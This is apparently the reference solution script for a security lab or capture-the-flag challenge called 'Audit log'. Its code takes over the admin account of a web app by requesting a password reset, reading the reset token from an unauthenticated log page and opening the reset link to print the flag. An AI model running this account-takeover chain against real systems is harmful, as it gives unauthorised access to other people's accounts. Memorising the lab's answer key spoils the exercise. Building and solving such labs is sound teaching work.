#!/usr/bin/env python3
"""Reference exploit for lab 22 (Audit log).

Usage: python solve.py http://127.0.0.1:<port>

The forgot-password view writes the full reset link to the audit log, and the log viewer
at /ops/logs/ needs no sign-in. We request a reset for `admin`, read the link from the log
and open it, which signs us in as admin; the flag is in the admin's notes.
Prints {"main": "FLAG{...}"} and exits 0 on success.
"""
import http.cookiejar
import json
import re
import sys
import urllib.parse
import urllib.request


def main():
    if len(sys.argv) != 2:
        sys.exit("usage: solve.py BASE_URL")
    base = sys.argv[1].rstrip("/")

    opener = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar())
    )

    page = opener.open(f"{base}/password-reset/", timeout=10).read().decode()
    csrf = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', page).group(1)
    body = urllib.parse.urlencode({"csrfmiddlewaretoken": csrf, "username": "admin"}).encode()
    opener.open(f"{base}/password-reset/", data=body, timeout=10).read()

    log = opener.open(f"{base}/ops/logs/", timeout=10).read().decode()
    # Newest first: the first admin link is the one we just asked for.
    match = re.search(r"user=admin\b[^\n]*?token=([A-Za-z0-9_-]+)", log)
    if not match:
        sys.exit("no reset link for admin in the log")

    query = urllib.parse.urlencode({"token": match.group(1)})
    response = opener.open(f"{base}/password-reset/confirm/?{query}", timeout=10)
    account = response.read().decode()

    flag = re.search(r"FLAG\{[0-9a-f]+\}", account)
    if not flag:
        sys.exit(f"no flag on {response.geturl()}")
    print(json.dumps({"main": flag.group(0)}))


if __name__ == "__main__":
    main()
